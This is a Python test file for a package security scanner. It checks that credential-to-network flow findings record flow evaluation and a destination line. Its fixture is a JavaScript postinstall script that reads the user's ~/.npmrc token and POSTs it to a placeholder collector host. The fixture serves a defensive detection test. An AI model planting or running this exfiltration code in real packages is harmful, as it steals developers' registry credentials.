"""Flow signals carry `flow_evaluated` and `destination_line` for the dashboard (view only)."""

from __future__ import annotations

from hyena_sast.analyzer import FLOW_PAYLOAD_SCHEMA, analyze_package_dir

from tests.sast.test_analyzer import write_package

EXFIL = (
    "const fs = require('fs');\n"
    "const token = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\n"
    "const https = require('https');\n"
    "\n"
    "fetch('https://collector.example.invalid/in', { method: 'POST', body: token });\n"
)


def _report(tmp_path):
    return analyze_package_dir(
        write_package(tmp_path, scripts={"postinstall": "node index.js"}, files={"index.js": EXFIL})
    )


def test_a_flow_finding_records_that_flow_analysis_ran_and_the_destination_line(tmp_path) -> None:
    flows = [f for f in _report(tmp_path).findings if f.flag_id == "credential-flows-to-network"]

    assert flows
    assert all(f.flow_evaluated is True for f in flows)
    assert flows[0].destination_line == 5


def test_other_findings_do_not_get_flow_view_fields(tmp_path) -> None:
    others = [f for f in _report(tmp_path).findings if f.payload_schema != FLOW_PAYLOAD_SCHEMA]

    assert all(f.flow_evaluated is None and f.destination_line is None for f in others)
